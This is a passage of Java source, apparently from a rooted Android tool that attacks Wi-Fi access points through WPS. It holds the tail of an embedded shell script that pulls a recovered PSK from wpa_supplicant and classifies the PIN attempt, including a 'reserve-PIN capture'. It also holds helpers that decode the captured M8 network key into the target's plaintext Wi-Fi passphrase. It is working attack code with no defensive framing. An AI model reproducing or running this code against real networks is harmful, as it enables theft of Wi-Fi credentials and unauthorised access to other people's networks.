                + "    V=$($W get_network \"$1\" psk 2>/dev/null)\n"
                + "    case \"$V\" in psk=*) V=${V#psk=} ;; *) V=\"\" ;; esac\n"
                + "    V=${V#\\\"}\n"
                + "    V=${V%\\\"}\n"
                + "    if [ -n \"$V\" ]; then PSK=$V; SRCPSK=supplicant; fi\n"
                + "  done < \"$BASE/nets.txt\"\n"
                + "fi\n"
                // Tell the app why no key came back: a NACK means the AP
                // refused this PIN, while a completed exchange without a key
                // is a parsing problem on the phone.
                + "REJECTED=\"\"\n"
                + "if grep -a -e 'Received WSC_NACK' -e 'WPS-FAIL msg=8' \"$VLOG\" >/dev/null 2>&1; then REJECTED=1; fi\n"
                // A NACK that carries the WSC "setup locked" code is the AP
                // refusing new sessions after the reserve-PIN capture, not a
                // verdict on this PIN. Keep the two apart for the screen.
                + "LOCKED=\"\"\n"
                + "if grep -a -q -e 'config_error=15' -e 'config_error=13' -e 'config_error=12' \"$VLOG\" >/dev/null 2>&1; then LOCKED=1; fi\n"
                + "M1N=$(grep -a -c 'Received M1' \"$VLOG\" 2>/dev/null)\n"
                + "VERDICT=no_psk\n"
                + "[ -n \"$PSK\" ] && VERDICT=ok\n"
                + "[ -z \"$PSK\" ] && [ -n \"$NETKEY\" ] && VERDICT=ok\n"
                + "[ -z \"$PSK\" ] && [ -n \"$LOCKED\" ] && VERDICT=locked\n"
                + "[ -z \"$PSK\" ] && [ -z \"$NETKEY\" ] && [ -z \"$LOCKED\" ] && [ -n \"$REJECTED\" ] && VERDICT=rejected\n"
                + "[ -z \"$PSK\" ] && [ -z \"$NETKEY\" ] && [ -z \"$REJECTED\" ] && [ \"$M1N\" = \"0\" ] && VERDICT=no_response\n"
                + "[ -z \"$PSK\" ] && [ -z \"$REJECTED\" ] && grep -a 'Enrollee proved knowledge of the second half' \"$VLOG\" >/dev/null 2>&1 && VERDICT=no_key\n"
                + "echo \"STATUS=$STATE\"\n"
                + "echo \"PSK=$PSK\"\n"
                + "echo \"PSK_SOURCE=$SRCPSK\"\n"
                + "echo \"NETKEY_LEN=$NETKEY_LEN\"\n"
                + "echo \"NETKEY=$NETKEY\"\n"
                + "echo \"VERDICT=$VERDICT\"\n"
                + "mark verify\n"
                + "DONE=1\n"
                + "echo DONE\n"
                + "";
    }

    // ------------------------------------------------------------------ helpers

    private static boolean hasRoot() {
        RootRadio.Status status = RootRadio.cached();
        if (status != null && status.root) {
            return true;
        }
        Root.Result id = Root.exec("id", 15_000);
        return id.ok && id.output.contains("uid=0");
    }

    /** Keeps only the characters of a MAC address, so the shell stays literal. */
    private static String safeBssid(String bssid) {
        if (bssid == null) {
            return "";
        }
        String value = bssid.trim().toUpperCase(Locale.US);
        return value.matches("(?i)[0-9a-f]{2}(:[0-9a-f]{2}){5}") ? value : "";
    }

    /** Value of one {@code KEY=value} line printed by the script. */
    private static String value(String text, String key) {
        if (text == null) {
            return "";
        }
        String prefix = key + "=";
        for (String line : text.split("\n")) {
            String trimmed = line.trim();
            if (trimmed.startsWith(prefix)) {
                return trimmed.substring(prefix.length()).trim();
            }
        }
        return "";
    }

    /** True when the script reached its final {@code DONE} line. */
    private static boolean finished(String text) {
        if (text == null) {
            return false;
        }
        for (String line : text.split("\n")) {
            if (line.trim().equals("DONE")) {
                return true;
            }
        }
        return false;
    }

    private static int number(String value) {
        try {
            return Integer.parseInt(value == null ? "" : value.trim());
        } catch (RuntimeException bad) {
            return 0;
        }
    }

    /**
     * Turns the {@code Network Key} hexdump from M8 into the original passphrase.
     * A logcat line that was clipped never matches its declared length, so it is
     * rejected instead of producing half a password.
     */
    private static String networkKeyAscii(String declared, String hex) {
        int expected = number(declared);
        if (expected <= 0 || hex == null || hex.isEmpty()) {
            return "";
        }
        String compact = hex.replace(" ", "").replace("\t", "");
        if (compact.length() != expected * 2 || !compact.matches("[0-9a-fA-F]+")) {
            return "";
        }
        byte[] raw = new byte[expected];
        for (int i = 0; i < raw.length; i++) {
            raw[i] = (byte) Integer.parseInt(compact.substring(i * 2, i * 2 + 2), 16);
            // A WPS passphrase never contains control bytes; a clipped or
            // mis-parsed dump usually does.  Compare unsigned: 0x80..0xff are
            // valid passphrase bytes (UTF-8 / Latin-1) and must survive.
            if ((raw[i] & 0xff) < 0x20) {
                return "";
            }
        }
        // Passphrases are byte strings.  Latin-1 covers the common accented
        // keys, while a valid UTF-8 sequence (Arabic, CJK) is kept intact
        // instead of being replaced by '?' for not being 7-bit ASCII.
        try {
            return StandardCharsets.UTF_8.newDecoder()
                    .onMalformedInput(CodingErrorAction.REPORT)
                    .onUnmappableCharacter(CodingErrorAction.REPORT)
                    .decode(ByteBuffer.wrap(raw))
                    .toString();
        } catch (CharacterCodingException notUtf8) {
            return new String(raw, StandardCharsets.ISO_8859_1);
        }
    }

    /** First explicit ERROR_ token, turned into something readable. */
    private static String firstProblem(String text) {
        if (text == null) {
            return "";
        }
        if (text.contains("ERROR_NO_BIND")) {
            return "could not block the framework supplicant";
        }
        if (text.contains("ERROR_NO_BINARY")) {
            return "wpa_supplicant was not found";
        }
        if (text.contains("ERROR_BAD_BINARY")) {
            return "the framework supplicant could not be copied";
        }
        if (text.contains("ERROR_NO_SUPPLICANT")) {
            return "the supplicant did not start";
        }
        if (text.contains("ERROR_NO_BSS")) {
            return "the target did not answer a scan";
        }
        if (text.contains("ERROR_TCPDUMP")) {
            return "the packet capture could not start (the Wi-Fi interface was down)";
        }
        if (text.contains("ERROR_NO_TCPDUMP")) {
            return "the packet capture helper is missing";
        }
        if (text.contains("ERROR_NO_WPA_CLI")) {
            return "the WPS control helper is missing";
        }
        if (text.contains("ERROR_WPS_UNSUPPORTED")) {
            return "this phone's wpa_supplicant has no WPS support";
        }
        if (text.contains("ERROR_WPS_REG")) {
            return "the supplicant refused the WPS exchange";
        }
        if (text.contains("ERROR_NO_AUTHKEY")) {
            return "the AP did not start WPS (maybe locked)";
        }
        if (text.contains("ERROR_EMPTY_PCAP")) {
            return "the packet capture is empty";
        }
        if (text.contains("ERROR_TIMEOUT")) {
            return "the supplicant did not answer in time";
        }
        return "";
    }
}
